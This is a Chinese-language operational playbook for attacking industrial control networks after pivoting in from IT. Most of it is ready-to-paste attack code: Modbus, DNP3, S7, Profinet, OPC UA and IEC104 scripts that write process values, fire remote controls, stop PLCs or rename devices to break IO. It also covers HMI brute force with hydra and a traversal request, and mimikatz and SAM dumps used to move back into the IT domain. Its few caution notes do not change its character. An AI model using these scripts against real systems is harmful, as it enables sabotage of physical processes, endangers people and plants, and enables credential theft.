# OT/工控网络实操作战卡
> 定位：从 IT 侧进到 OT 网段后的头 1-3 小时打点卡 —— 被动摸资产、按协议做读写验证、判定一次写操作落到产线上的真实影响。
> 适用层：Purdue L0-L3（PLC/RTU/HMI/工程站/Historian）与 L3.5 DMZ 跳板、供应商远程维护通道。
> 交付口径：每条命令带端口、带工具名、可直接粘贴；先只读取证，再动写。

## 一、OT 侦察（被动优先）
### 1.1 镜像流量：先把主力工业端口一次抓全
```bash
sudo tcpdump -i eth1 -nn -s0 -B 32768 -w /cases/ot-$(date +%F-%H%M).pcap \
  'tcp port 502 or tcp port 102 or tcp port 20000 or tcp port 44818 or tcp port 4840 \
   or tcp port 2404 or udp port 47808 or udp port 34962 or udp port 34964 or udp port 161 or ether proto 0x8892'
```
只抓 Modbus 写功能码（MBAP 头 7 字节后是功能码；`tcp[12]` 取 TCP data offset，兼容带选项的包）：
```bash
# FC 5/6/15/16 = 写单线圈、写单寄存器、写多线圈、写多寄存器
sudo tcpdump -i eth1 -nn -A \
 'tcp port 502 and (tcp[((tcp[12]&0xf0)>>2)+7] = 5 or tcp[((tcp[12]&0xf0)>>2)+7] = 6 \
  or tcp[((tcp[12]&0xf0)>>2)+7] = 15 or tcp[((tcp[12]&0xf0)>>2)+7] = 16)'
sudo tcpdump -i eth1 -nn -A 'tcp port 102 and tcp[((tcp[12]&0xf0)>>2)+17] = 0x29'   # S7 停机 TPKT4+COTP3+头10
sudo tcpdump -i eth1 -nn -A 'tcp port 2404 and tcp[((tcp[12]&0xf0)>>2)+6]  = 0x2d'   # IEC104 单点遥控
sudo tcpdump -i eth1 -nn -X 'tcp port 20000 and tcp[((tcp[12]&0xf0)>>2)] = 0x05 and tcp[((tcp[12]&0xf0)>>2)+1] = 0x64'  # DNP3
```
### 1.2 Zeek：Modbus / DNP3 / S7 / ENIP 全解析
```bash
sudo apt install zeek            # 或 docker run --net=host -v /cases:/cases zeek/zeek
cd /cases && zeek -r ot.pcap local && ls modbus.log dnp3.log s7comm.log enip.log conn.log
cat modbus.log  | zeek-cut ts id.orig_h id.resp_h unit_id func | grep -Ei 'WRITE' | sort | uniq -c | sort -rn
cat modbus.log  | zeek-cut id.orig_h id.resp_h exception | grep -vE '\t-?$' | sort | uniq -c   # 异常码激增=在灌非法包
cat dnp3.log    | zeek-cut id.orig_h id.resp_h function | sort | uniq -c | sort -rn | head -20
cat conn.log    | zeek-cut id.orig_h id.resp_h id.resp_p proto orig_bytes resp_bytes | sort -u | column -t
```
拓扑出图（`conn.log` 两列直接喂 graphviz）：
```bash
awk -F'\t' '!/^#/{print "\""$3"\" -> \""$5"\" [label=\""$6"\"];"}' conn.log | sort -u > edges.dot
printf 'digraph ot{rankdir=LR;node[shape=box];\n' > ot.dot && cat edges.dot >> ot.dot && echo '}' >> ot.dot && dot -Tsvg ot.dot -o ot.svg
```
### 1.3 Malcolm / GrassMarlin 部署
```bash
# Malcolm：Zeek + Suricata + Arkime + OpenSearch 全流量栈，自带 OT 协议面板
git clone https://github.com/cisagov/Malcolm.git && cd Malcolm && ./scripts/install.py
docker compose pull && docker compose up -d          # https://127.0.0.1：Arkime 会话 / Hedgehog 协议柱状图
./scripts/import.sh /cases/ot-2026-11-22.pcap        # 灌历史 pcap
# GrassMarlin：pcap 直接出 OT 拓扑（Windows，Java 8+）
git clone https://github.com/nsacyber/GRASSMARLIN.git && java -jar GRASSMARLIN/dist/GRASSMARLIN.jar
# 菜单 File → Import PCAP → Logical / Physical 两个视图互相对照
```
### 1.4 主动扫描：`-sT` 与 `-sS` 的差别，和 PLC 掉线的真实机理
| 手法 | 报文 | 对设备的影响 |
|---|---|---|
| `-sS` 半开 | SYN → SYN/ACK → **RST** | 设备侧表项要等自身超时才释放；老 PLC 连接资源只有 8 个，几十个半开就占满 |
| `-sT` 全开 | SYN → SYN/ACK → ACK → **FIN/RST** | 握手完成、堆栈正常回收；但每次 connect 都写设备诊断缓冲区，日志留痕 |
| `-sV` 版本探测 | 追加协议握手/畸形包 | 老固件解析器崩：Modbus 超长 PDU、S7 非法 COTP 参数、HTTP 管理页畸形 URI |
PLC 掉线的四类真实原因：① 连接资源耗尽（S7-300/400 的 PG/OP 连接数固定，低端 CPU 只有 8 个，扫满后 HMI 周期刷新直接断）；② 单 socket 协议栈（老 Modicon 与国产 RTU 的 Modbus 监听队列只有一条，并发 connect 卡死到重启）；③ 广播风暴（`DCP Identify All`、LLDP、BACnet Who-Is 走广播/组播，把实时循环 RT 帧挤掉）；④ 管理页内存缺陷（HTTP/SNMP 解析溢出，设备掉进 bootloader）。
按这个节奏扫，不掉线：
```bash
nmap -sT -Pn -n -p502 --max-retries 1 --host-timeout 30s --scan-delay 1s 10.0.0.10      # 单设备单端口最小指纹
nmap -sT -Pn -n -p502,102,20000,44818,4840,2404 --open --max-retries 1 \
     --scan-delay 800ms --max-parallelism 4 10.0.0.0/24                                  # 网段只判端口开没开
```
NSE（这几个只发标准读请求，不改设备状态）：
```bash
nmap -p502   --script modbus-discover --script-args='modbus-discover.aggressive=true' 10.0.0.10
nmap -p502   --script modbus-discover --script-args='modbus-discover.unit=1,2,3,255' 10.0.0.10
nmap -p102   --script s7-info --script-args='s7-info.rack=0,s7-info.slot=1' 10.0.0.30
nmap -p20000 --script dnp3-info 10.0.0.20 ; nmap -p44818 --script enip-info 10.0.0.50
nmap -p2404  --script iec-identify 10.0.0.40 ; nmap -sU -p47808 --script bacnet-info 10.0.0.0/24
nmap -p34962-34964 --script profinet-cm-lookup 10.0.0.0/24
nmap -p80,443,8080 --script http-title,http-headers,http-favicon 10.0.0.0/24
```
### 1.5 网络分层识别：Purdue 模型与 IT/OT 边界
| 层 | 设备 | 协议与端口 | 打点价值 |
|---|---|---|---|
| L0 现场层 | 传感器、执行器、变频器、远程 IO | Profinet RT、IO-Link、4-20mA | 只读，动的代价最大 |
| L1 控制层 | PLC、RTU、安全控制器 | S7comm 102、Modbus 502、ENIP 44818、DNP3 20000、IEC104 2404 | 写寄存器 = 直接改工艺 |
| L2 监控层 | HMI、SCADA、OPC 服务器 | 4840、135/445、1433、8080 | 拿凭据、拿画面工程 |
| L3 运营层 | 工程站、Historian、资产管理 | SMB、RDP、PI Web API 443、SQL 1433 | 双网卡跳板、全量点表 |
| L3.5 DMZ | 镜像/杀毒/补丁服务器、跳板机、数据二极管 | 443、3389、单向 TCP | 唯一跨区通道 |
| L4/L5 | ERP、邮件、域控 | 88/389/445 | 回 IT 域的落点 |
```bash
nmap -sS -Pn -n -p445,3389,443 --reason 172.16.10.1   # 有 RST=双向；无回包=单向或 drop（数据二极管 Waterfall/Fox-IT 特征）
arp-scan -I eth1 10.0.0.0/24 ; arp-scan -I eth0 172.16.10.0/24
comm -12 <(arp-scan -I eth1 10.0.0.0/24 | awk '{print $2}' | sort) <(arp-scan -I eth0 172.16.10.0/24 | awk '{print $2}' | sort)
```
### 1.6 厂商识别：MAC OUI + 头字段 + 端口组合
```bash
grep -iE 'siemens|schneider|rockwell|allen|mitsubishi|telemecanique|wago|beckhoff|phoenix|abb' /usr/share/nmap/nmap-mac-prefixes
nmap -sn 10.0.0.0/24 | grep -iE 'MAC Address' ; arp -an
snmpwalk -v2c -c public 10.0.0.10 1.3.6.1.2.1.1      # sysDescr 一步出型号+固件；.1.1.5 = sysName（现场常写工位名）
curl -s -I http://10.0.0.10/ ; curl -s http://10.0.0.10/ | grep -iE '<title>|generator' ; whatweb -a 3 http://10.0.0.10/
```
常见 OUI：西门子 `00:0E:8C / 00:1B:1B / 20:87:56 / 28:63:36`，施耐德 `00:00:54 / 00:80:F4`（Telemecanique），罗克韦尔 `00:00:BC / 00:1D:9C`。
| 开放端口 | 判读 |
|---|---|
| 102 + 135 + 445 | 西门子 S7 站 + 同机 Windows（工程站/上位机） |
| 502 + 80 | Modicon / 第三方 Modbus 网关（Moxa、Digi） |
| 44818 + 2222 + 80 | Rockwell ControlLogix / CompactLogix（2222 是 ENIP over TCP 隐性端口） |
| 4840 + 135 | OPC UA 服务器，Windows 承载多半是 KEPServerEX |
| 2404 | IEC 60870-5-104 RTU 或电力网关 |
| 47808/udp + 80 | BACnet 楼控（暖通、门禁联动） |
| 34962-34964/udp | Profinet IO 设备（DCP/RT 都在 0x8892） |
| 20000 + 40000 | DNP3 串口服务器/RTU（SEL、ABB RTU） |

## 二、协议实操（端口 + 工具 + 读写命令）
### 2.1 Modbus TCP（502）：无认证，能连上就能写
```python
# pip install pymodbus==3.6.6
import struct
from pymodbus.client import ModbusTcpClient
from pymodbus.payload import BinaryPayloadDecoder
from pymodbus.constants import Endian
HOST, PORT, UNIT = '10.0.0.10', 502, 1
c = ModbusTcpClient(HOST, port=PORT, timeout=3); c.connect()
rr = c.read_holding_registers(address=0, count=8, slave=UNIT)      # pymodbus 2.x 用 unit=
print('HR0-7 :', rr.registers)
print('CO0-15:', c.read_coils(0, 16, slave=UNIT).bits)
print('IR0-7 :', c.read_input_registers(0, 8, slave=UNIT).registers)
print('DI0-15:', c.read_discrete_inputs(0, 16, slave=UNIT).bits)
dec = BinaryPayloadDecoder.fromRegisters(rr.registers[0:2], byteorder=Endian.Big, wordorder=Endian.Big)
print('float@0:', dec.decode_32bit_float())                        # 工程值多半在 32 位浮点里
print(c.write_register(address=100, value=1234, slave=UNIT))        # FC6
print(c.write_registers(address=200, values=[11, 22, 33], slave=UNIT))   # FC16
print(c.write_coil(address=5, value=True, slave=UNIT))             # FC5
print(c.write_coils(address=16, values=[True, False, True], slave=UNIT)) # FC15
c.write_registers(300, list(struct.unpack('>HH', struct.pack('>f', 12.5))), slave=UNIT)
c.close()
```
```bash
sudo apt install mbtget            # 或 git clone https://github.com/sourceperl/mbtget && make
mbtget -a 1 -r 0 -n 8 -p 502 10.0.0.10          # FC3 从 0 读 8 个寄存器
mbtget -f 1 -a 1 -r 0 -n 16 -p 502 10.0.0.10    # FC1 读线圈
mbtget -f 5 -w 1 -a 1 -r 5 -p 502 10.0.0.10     # FC5 线圈 5 = ON（写）
mbtget -f 6 -w 4321 -a 1 -r 100 -p 502 10.0.0.10
mbtget -f 16 -w 1 -w 2 -w 3 -a 1 -r 200 -p 502 10.0.0.10
gem install modbus-cli && modbus read 10.0.0.10 40001 8 && modbus write 10.0.0.10 40001 1234
modpoll -m tcp -a 1 -r 1 -c 8 -t 4 -1 10.0.0.10              # 保持寄存器
modpoll -m tcp -a 1 -r 1 -c 1 -t 0 -1 10.0.0.10              # 线圈
modpoll -m tcp -a 1 -r 101 -t 4 -1 10.0.0.10 1234            # 写 101
```
无认证的落点：MBAP 头只有事务号、协议号、长度、单元号，PDU 里没有会话、没有口令、没有签名；802.1X 与防火墙 ACL 是唯一屏障。取设备身份走 FC43/MEI 0x0E（Read Device Identification）：
```python
import socket, struct
def read_devid(host, unit=1, port=502, tid=1):
    pdu  = bytes([0x2B, 0x0E, 0x01, 0x00])                      # FC43 / MEI 0x0E / 基本 / 对象0
    mbap = struct.pack('>HHHB', tid, 0, len(pdu) + 1, unit)
    s = socket.create_connection((host, port), timeout=3); s.sendall(mbap + pdu)
    data = s.recv(2048)[9:]; s.close()                          # 跳过响应 MBAP
    out, off = {}, 7
    for _ in range(data[5]):
        oid, ln = data[off], data[off + 1]
        out[oid] = data[off + 2:off + 2 + ln].decode('latin1'); off += 2 + ln
    return out        # {0:'厂商',1:'产品码',2:'版本',3:'序列/URL'}
print(read_devid('10.0.0.10'))
```
### 2.2 DNP3（20000）：完整性轮询与直接遥控
```python
# pip install pydnp3
from pydnp3 import opendnp3, openpal, asiopal, asiodnp3
class SOE(opendnp3.ISOEHandler):            # Start / End / Process 三个回调必须实现
    def Start(self): pass
    def End(self): pass
    def Process(self, info, values):
        for v in values: print(info.GetGroup(), info.GetVariation(), v)
manager = asiodnp3.DNP3Manager(1)
chan    = manager.AddTCPClient('dnp3', opendnp3.levels.NORMAL, asiopal.ChannelRetry().Default(), '10.0.0.20', '0.0.0.0', 20000, SOE())
cfg     = asiodnp3.MasterStackConfig()
cfg.link.LocalAddr, cfg.link.RemoteAddr = 1, 10            # 主站地址 / 从站地址
master  = chan.AddMaster('master', opendnp3.levels.NORMAL, SOE(), cfg); master.Enable()
master.ScanAllObjects(openpal.TimeDuration().Seconds(30), opendnp3.TaskConfig().Default())        # 完整性轮询 = Class 0/1/2/3
master.AddClassScan(opendnp3.ClassField(opendnp3.ClassField.CLASS_0), openpal.TimeDuration().Seconds(10), opendnp3.TaskConfig().Default())
master.DirectOperate(opendnp3.ControlRelayOutputBlock(opendnp3.ControlCode.LATCH_ON), 0)          # 不 select 直接遥控 index 0
```
不装库、直接拼帧（链路层 CRC 是 CRC-16/DNP，反射多项式 0xA6BC）：
```python
import socket, struct, time
def _tbl():
    t = []
    for i in range(256):
        c = i
        for _ in range(8): c = (c >> 1) ^ 0xA6BC if c & 1 else c >> 1
        t.append(c & 0xFFFF)
    return t
T = _tbl()
def crc_dnp(b):
    c = 0
    for x in b: c = (c >> 8) ^ T[(c ^ x) & 0xFF]
    return struct.pack('<H', (~c) & 0xFFFF)
def dnp3(dest, src, user):
    hdr = bytes([0x05, 0x64, 5 + len(user), 0xC4]) + struct.pack('<HH', dest, src)   # 0xC4=非确认用户数据
    f = hdr + crc_dnp(hdr)
    for i in range(0, len(user), 16):
        blk = user[i:i + 16]; f += blk + crc_dnp(blk)
    return f
integrity = bytes([0xC0, 0xC1, 0x01, 0x3C, 0x01, 0x06])     # 传输头 + Read g60v1 qual 0x06
crob      = bytes([0x03, 0x01]) + b'\x00' * 4 + b'\x00' * 4 + b'\x00'   # LATCH_ON / count1 / on / off / status
direct_on = bytes([0xC0, 0x05, 0x0C, 0x01, 0x17, 0x01, 0x00]) + crob    # DirectOperate g12v1 index0
s = socket.create_connection(('10.0.0.20', 20000), timeout=5)
s.sendall(dnp3(10, 1, integrity)); time.sleep(1); print('poll   ', s.recv(8192).hex())
s.sendall(dnp3(10, 1, direct_on)); time.sleep(1); print('operate', s.recv(1024).hex())
```
```bash
pip install dnp3     # 点表测绘：dnp3map
dnp3map --host 10.0.0.20 --port 20000 --master-address 1 --outstation-address 10 --start 0 --stop 31 --binary --analog --counter -o dnp3_points.json
```
### 2.3 S7comm（102）：DB 块读写与 PLC 启停
```python
# pip install python-snap7
import snap7
from snap7.util import get_bool, get_int, get_real, set_int, set_real
cli = snap7.client.Client()
cli.connect('10.0.0.30', 0, 1)        # 机架 0 槽 1（S7-300 常为 0/2，S7-1200/1500 为 0/1）
print(cli.get_cpu_info())             # Module type / Serial / AS name
print(cli.get_cpu_state())            # 'S7CpuStatusRun' / 'S7CpuStatusStop'
raw = cli.db_read(1, 0, 16)           # DB 号, 起始字节, 长度
print('DB1.0 real:', get_real(raw, 0), 'int:', get_int(raw, 4), 'bit3:', get_bool(raw, 8, 3))
buf = bytearray(4); set_real(buf, 0, 12.5); cli.db_write(1, 0, buf)      # DB1.DBD0 = 12.5
buf2 = bytearray(2); set_int(buf2, 0, 450); cli.db_write(1, 10, buf2)    # DB1.DBW10 = 450
print(cli.read_area(snap7.types.Areas.MK, 0, 0, 4).hex())                # M 区；PE=输入 PA=输出 CT=计数 TM=定时
cli.write_area(snap7.types.Areas.PA, 0, 0, bytearray([0x01]))            # QB0 = 0x01
cli.plc_stop(); cli.plc_cold_start(); print(cli.get_cpu_state())         # 产线级动作：RUN→STOP
cli.disconnect()
```
```bash
nmap -p102 --script s7-info --script-args='s7-info.rack=0,s7-info.slot=1' 10.0.0.30   # Module Type / Serial / Firmware
snap7-client 10.0.0.30 0 1          # snap7 交互客户端：read / write / stop / start
```
S7 通信层没有口令，读写只受机架槽位与会话资源限制；`plc_stop` 落到 CPU 上就是 RUN→STOP，输出按组态安全位复位。
### 2.4 Profinet：DCP 发现与设备命名劫持
```bash
nmap -p34962-34964 --script profinet-cm-lookup 10.0.0.0/24
nmap -sU -p34964 --script profinet-cm-lookup --script-args='profinet-cm-lookup.timeout=8' 10.0.0.5
```
```python
from scapy.all import Ether, Raw, sendp, sniff
# DCP Identify All：EtherType 0x8892，组播 01:0e:cf:00:00:00，FrameID 0xFEFE
identify = bytes.fromhex('fefe0500' '00000001' '0001' '0004' 'ffff' '0000')
sendp(Ether(dst='01:0e:cf:00:00:00', src='02:00:00:00:00:01', type=0x8892) / Raw(load=identify), iface='eth0', verbose=False)
sniff(iface='eth0', filter='ether proto 0x8892', timeout=8,
      prn=lambda p: print(p[Raw].load.hex()) if p.haslayer(Raw) else None)
# 响应：Option 0x02/Sub 0x01=设备名，Sub 0x02=设备类型，Option 0x01=IP 参数
```
DCP Set（ServiceID 0x04）改设备名或 IP：
```python
import struct
from scapy.all import Ether, Raw, sendp
def blk(opt, sub, payload):
    b = bytes([opt, sub]) + struct.pack('>H', len(payload)) + payload
    return b + (b'\x00' if len(payload) % 2 else b'')
def frame(service, blocks, xid=1):
    body = b''.join(blocks)
    return b'\xfe\xfe' + bytes([service, 0x00]) + struct.pack('>I', xid) + struct.pack('>H', 1) + struct.pack('>H', len(body)) + body
mac, old, new = '00:1b:1b:aa:bb:cc', b'old-name', b'line1-plc01'
f = frame(0x04, [blk(0x82, 0x02, old), blk(0x02, 0x02, new)])          # 0x82 = 带 filter 标志的 Option 0x02
sendp(Ether(dst=mac, src='02:00:00:00:00:01', type=0x8892) / Raw(load=f), iface='eth0')
ip = frame(0x04, [blk(0x81, 0x02, old), blk(0x01, 0x02, bytes([10,0,0,99]) + bytes([255,255,255,0]) + bytes(4))])
sendp(Ether(dst=mac, src='02:00:00:00:00:01', type=0x8892) / Raw(load=ip), iface='eth0')
```
名字一改，IO 控制器按名字建循环连接，原设备进入 "no name / duplicate name"，PROFINET 循环断开、PLC 报站故障。
### 2.5 OPC UA（4840）：匿名连接与节点浏览
```bash
pip install asyncua opcua-client && opcua-client opc.tcp://10.0.0.40:4840     # GUI 点 Anonymous，直接展开地址空间
```
```python
import asyncio
from asyncua import Client, ua
async def main():
    cli = Client(url='opc.tcp://10.0.0.40:4840', timeout=5)
    cli.application.set_trust_all_certificates()          # 自签证书一律信任（等价于点掉 HMI 的信任框）
    async with cli:
        print('namespaces:', await cli.get_namespace_array())
        for ch in await cli.nodes.objects.get_children(): print(await ch.read_browse_name())
        dev = await cli.nodes.objects.get_child(['2:DeviceSet'])
        for ch in await dev.get_children(): print('  ', await ch.read_browse_name(), await ch.read_value())
        node = cli.get_node('ns=2;s=Channel1.Device1.Tag1')
        print('value:', await node.read_value(), await node.read_data_type_as_variant_type())
        await node.write_value(ua.DataValue(ua.Variant(42.0, ua.VariantType.Double)))
asyncio.run(main())
```
服务端配成 `SecurityPolicy None` 时匿名即可读写；带账号的直接塞会话：
```python
cli = Client(url='opc.tcp://10.0.0.40:4840'); cli.set_user('admin'); cli.set_password('admin')
```
### 2.6 IEC 60870-5-104（2404）：总召唤与遥控
```python
import socket, struct
def i_frame(asdu, tx=0, rx=0):
    return bytes([0x68, len(asdu) + 4, (tx << 1) & 0xFE, (tx >> 7) & 0xFF, (rx << 1) & 0xFE, (rx >> 7) & 0xFF]) + asdu
def u_frame(cf):
    return bytes([0x68, 0x04, cf, 0x00, 0x00, 0x00])     # 0x07 STARTDT act / 0x0B con / 0x13 STOPDT / 0x43 TESTFR
CA, IOA = 1, 100
gi = bytes([0x64, 0x01, 0x06, 0x00]) + struct.pack('<H', CA) + b'\x00\x00\x00' + bytes([0x14])              # C_IC_NA_1 总召唤 COT=6 QOI=20
sc = bytes([0x2D, 0x01, 0x06, 0x00]) + struct.pack('<H', CA) + IOA.to_bytes(3, 'little') + bytes([0x01])    # C_SC_NA_1 单点遥控 合闸执行
dc = bytes([0x2E, 0x01, 0x06, 0x00]) + struct.pack('<H', CA) + IOA.to_bytes(3, 'little') + bytes([0x02])    # C_DC_NA_1 双点遥控 ON
s = socket.create_connection(('10.0.0.40', 2404), timeout=5)
s.sendall(u_frame(0x07)); print('STARTDT con:', s.recv(64).hex())     # 期望 68 04 0b 00 00 00
s.sendall(i_frame(gi)); print('GI:', s.recv(8192).hex())
s.sendall(i_frame(sc, tx=1, rx=1)); print('SC:', s.recv(512).hex())
s.sendall(u_frame(0x13))
```
```c
/* lib60870-C：git clone https://github.com/mz-automation/lib60870 */
#include "cs104_connection.h"
Cs104Connection con = Cs104Connection_create("10.0.0.40", 2404);
Cs104Connection_setConnectTimeout(con, 5000);
if (Cs104Connection_connect(con)) {
    Cs104Connection_sendStartDT(con);
    Cs104Connection_sendInterrogationCommand(con, IEC60870_COT_ACT, 1, IEC60870_QOI_STATION);
    Cs104Connection_sendControlCommand(con, IEC60870_COT_ACT, 1, 100, IEC60870_SCS_ON);
}
/* 1.x 前缀是 CS104_Connection_*，2.x 改成 Cs104Connection_* */
```
总召唤拿到全站遥测/遥信快照；`SCO` 的 SELECT 位（0x80）置 1 = 先选后执行，COT=6 = 执行。
### 2.7 EtherNet/IP（44818）：cpppo 读写标签
```bash
pip install cpppo
python -m cpppo.server.enip.list_services   --address 10.0.0.50 --print --human
python -m cpppo.server.enip.get_attribute   --address 10.0.0.50 --print --human 'TAG1' 'TAG2'
python -m cpppo.server.enip.get_attribute   --address 10.0.0.50 'PRODUCT_NAME' 'SERIAL'
python -m cpppo.server.enip.get_attribute   --address 10.0.0.50 '(TAG1=123)'          # 写标签
nmap -p44818 --script enip-info 10.0.0.50    # Vendor / Device Type / Product Name / Revision
```
```python
from cpppo.server.enip.get_attribute import proxy_simple
with proxy_simple('10.0.0.50') as via:
    vals, = via.read(['TAG1', 'TAG2', 'Program:MainProgram.Counter'])
    for tag, value in vals: print(tag, '=', value)
    ok, = via.write([('TAG1', 123), ('Program:MainProgram.Counter', 7)]); print('write ok:', ok)
```

## 三、HMI / SCADA 应用层
### 3.1 常见漏洞类型与验证手法
| 类型 | 验证命令 | 判读 |
|---|---|---|
| 默认口令 | `hydra -l admin -P pass.txt -s 80 -f 10.0.0.60 http-post-form "/login:username=^USER^&password=^PASS^:F=Invalid"` | 登录页无锁定、无验证码 |
| 硬编码凭据 | `grep -rEai 'passw\|pwd\|credential\|connstring' /mnt/proj/ \| head -50` | 导出的工程/脚本里明文 |
| 无认证访问 | `curl -s http://10.0.0.60/screens/ http://10.0.0.60/data/values` | 直接返回画面或标签值 |
| ActiveX 控件 | `reg query "HKLM\SOFTWARE\Classes\CLSID" /s /f "InprocServer32" \| findstr /i .ocx` | 老 HMI 走 IE + 未签名 ocx |
| 工程文件泄露 | `curl -s http://10.0.0.60/../project.pdb -o -` | 目录穿越 + 工程文件 |
现网常留的出厂口令（现场多已改，先跑小字典，再试 `admin/空`）：Ignition `admin/password`；Wonderware InTouch 旧版 `administrator/wonderware`；KEPServerEX 默认允许匿名、用户表常为空；Moxa NPort `admin/空`；WAGO 750 Web `admin/wago`；Cisco IE `cisco/cisco`；国产组态（组态王/力控/亚控）装完常留空口令或 `admin/admin`。
```bash
hydra -L users.txt -p '' -s 80 10.0.0.60 http-get-form "/login.asp:user=^USER^&pass=^PASS^:F=error"
hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -f 10.0.0.60 http-get-form "/login.asp:user=^USER^&pass=^PASS^:F=error"
# 跑 Windows 的 HMI/工程站，先把回 IT 域最快的门过一遍
nmap -Pn -p445 --script "smb-vuln-*" 10.0.0.60 ; nmap -Pn -p3389 --script rdp-enum-encryption 10.0.0.60
nxc smb 10.0.0.0/24 -u '' -p '' --shares ; nxc smb 10.0.0.60 -u guest -p '' --sam
```
对应 CVE：MS17-010（CVE-2017-0144）、BlueKeep（CVE-2019-0708）、Zerologon（CVE-2020-1472）、PrintNightmare（CVE-2021-34527）、Log4Shell（CVE-2021-44228，Ignition 与各类 Java Web HMI）。
### 3.2 Web HMI 指纹识别
```bash
whatweb -a 3 https://10.0.0.60/
curl -sk -I https://10.0.0.60/ | grep -iE 'server|x-powered-by|set-cookie'
curl -sk https://10.0.0.60/ | grep -iE '<title>|\.js|\.css' | head -20
nmap -p443 --script ssl-cert,http-headers,http-title 10.0.0.60
```
```python
import codecs, mmh3, requests      # favicon 哈希跨资产关联：同一厂商 HMI 一眼认出
requests.packages.urllib3.disable_warnings()
r = requests.get('https://10.0.0.60/favicon.ico', verify=False, timeout=5)
print('http.favicon.hash:', mmh3.hash(codecs.encode(r.content, 'base64')))
```
指纹要点：`Server: Miniweb`/S7 类头 → 西门子集成 Web；`/WebVisu/` 路径 → CODESYS 系（WAGO、倍福、部分国产 PLC，历史上有无认证工程下载）；`/MainSystem/` → Ignition；带 `?name=` 的 ASP 页 → 老 iFIX WebServer。
### 3.3 Historian 查询接口
```bash
# OSIsoft / AVEVA PI Web API（443）
curl -sk -u 'domain\user:pass' "https://10.0.0.70/piwebapi/points?path=\\\\PISRV\\SINUSOID"
curl -sk -u 'domain\user:pass' "https://10.0.0.70/piwebapi/streams/F1Abc.../recorded?startTime=*-7d&maxCount=100"
curl -sk -u 'domain\user:pass' "https://10.0.0.70/piwebapi/dataservers" | jq '.Items[].Name'
# Wonderware / AVEVA Historian（SQL Server 1433，库 Runtime，表 History）
sqlcmd -S 10.0.0.70 -U sa -P 'pass' -Q "SELECT TOP 20 TagName,DateTime,Value,Quality FROM History ORDER BY DateTime DESC"
sqlcmd -S 10.0.0.70 -U sa -P 'pass' -Q "SELECT TagName,EngUnits,Description FROM Tag"    # 全量点表+工程单位 = 工艺语义
```
PI 的 AF 分析、Wonderware 的 `History` 表、GE Proficy 的 `ihTags`/`ihHistory` 同一套路：先枚举点表，再拉时间序列，工艺节奏就出来了。

## 四、从 OT 回 IT（跳板）
### 4.1 OT 网络的出网能力
工程站与 Historian 八成双网卡：一块在 L2 跟 PLC 说话，一块在 L3 跟 IT 域说话。
```cmd
ipconfig /all & route print & arp -a & netstat -ano | findstr LISTENING
systeminfo | findstr /i "domain" & nltest /dsgetdc:corp.local
```
```bash
nmap -sT -Pn -n -p445,3389,53,88 --open 172.16.10.0/24      # OT 段主机能否到 IT 的 445/3389/53/88
```
### 4.2 从 HMI 拿 Windows 凭据 → 回 IT 域
```cmd
:: HMI 常年 auto-logon，交互会话里的明文口令收益最高
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "sekurlsa::tickets /export" exit
reg save HKLM\SAM C:\temp\sam.hiv & reg save HKLM\SYSTEM C:\temp\sys.hiv & reg save HKLM\SECURITY C:\temp\sec.hiv
cmdkey /list & dir %APPDATA%\Microsoft\Credentials /a & dir %LOCALAPPDATA%\Microsoft\Vault /a
:: SCADA/Historian 的库连接串常是域账号
findstr /s /i /c:"Password" C:\*.config C:\*.xml C:\*.ini & findstr /s /i /c:"Data Source" C:\ProgramData\*.xml
```
```powershell
Get-ChildItem "$env:APPDATA\Microsoft\Credentials" -Force
.\mimikatz.exe "dpapi::cred /in:C:\Users\hmi\AppData\Local\Microsoft\Credentials\<GUID>" "exit"
Get-ChildItem 'C:\Program Files (x86)\Siemens' -Recurse -Include *.db,*.mdf -ErrorAction SilentlyContinue   # WinCC 用户库
```
拿到域账号后按常规横向：`nxc smb` 打点 → `psexec.py`/`wmiexec.py` 执行 → `secretsdump.py -just-dc` 拖 NTDS。HMI 账号常在域内 `Operators` 组，同权限的 IT 主机一堆。
### 4.3 供应商远程维护通道
```cmd
netstat -ano | findstr ":5938 :7070 :6568"        :: TeamViewer / AnyDesk / GoTo
type "C:\Program Files (x86)\TeamViewer\Connections_incoming.txt"    :: 供应商 ID + 历史连接记录
reg query "HKLM\SOFTWARE\WOW6432Node\TeamViewer" /v Version
rasdial & netsh ras show config                    :: 拨号/串口调制解调器
dir "C:\Program Files (x86)\*VPN*" ; reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
```
三个固定弱点：账号共享（一个 `vendor01` 全厂用）、口令永不轮换、跳板机与 OT 同段且常开 3389。摸到 VPN 集中器就等于拿到一条从外网进 L2 的常开隧道。

## 五、影响评估（不实操也要能判）
### 5.1 读 / 写 / 停机三级影响对照
| 级别 | 具体动作 | 协议与功能码 | 落地产线影响 |
|---|---|---|---|
| 只读 | 读保持寄存器、读线圈、读设备标识、完整性轮询 | Modbus FC1/2/3/4、FC43、DNP3 Read g60、S7 `db_read`、ENIP `get_attribute` | 无工艺影响，只占连接槽位、写设备诊断缓冲区 |
| 参数写 | 写设定值、配方、限值、时间同步 | Modbus FC6/16、S7 `db_write`、ENIP `write`、OPC UA `write_value` | 改闭环给定值：产品超差、批量报废、能耗异常；超量程会被 PLC 限幅吞掉或触发报警 |
| 离散写 | 写线圈、写输出点、遥控 | Modbus FC5/15、S7 `write_area(PA,…)`、DNP3 CROB、IEC104 C_SC_NA_1 | 直接驱动执行机构：阀门开合、泵启停、断路器分合，误动一次就是非计划停车或设备损伤 |
| 停机 | CPU STOP、冷/热启动、复位 | S7 `plc_stop`/`plc_cold_start`、DNP3 Cold Restart(0x0D)、IEC104 复位 | 全站输出进安全位、产线停摆，恢复要人工确认 + 重新组态 |
| 组态改 | 改设备名/IP、下载程序、改 IO 映射 | Profinet DCP Set、S7 下载、ENIP 组态 | PROFINET 循环断开、站故障；下载失败会把 CPU 留在 STOP |
判定一条写命令落点的三步：① 看功能码属哪一级；② 读回目标地址在 PLC 里的符号名（对 TIA/RSLogix 符号表）；③ 看这个符号驱动哪个执行器（画面位号 → 现场设备）。
### 5.2 实操边界
1. **先读后写**：写之前做完整读快照（寄存器 + 线圈 + 设备标识），写完立刻再读比对，把原值写回去。
2. **仿真验证**：同一份代码先在 `conpot` 或真实 PLC 的离线副本上跑通，再进现场。
3. **一次只改一个点**：批量写必然踩联锁，联锁一响整线停。
```bash
pip install conpot
conpot --template default --logfile /var/log/conpot.log        # 蜜罐集群，练手不碰真设备
sudo conpot --template modbus --logfile /var/log/conpot.log    # 起 502 的 Modbus 蜜罐
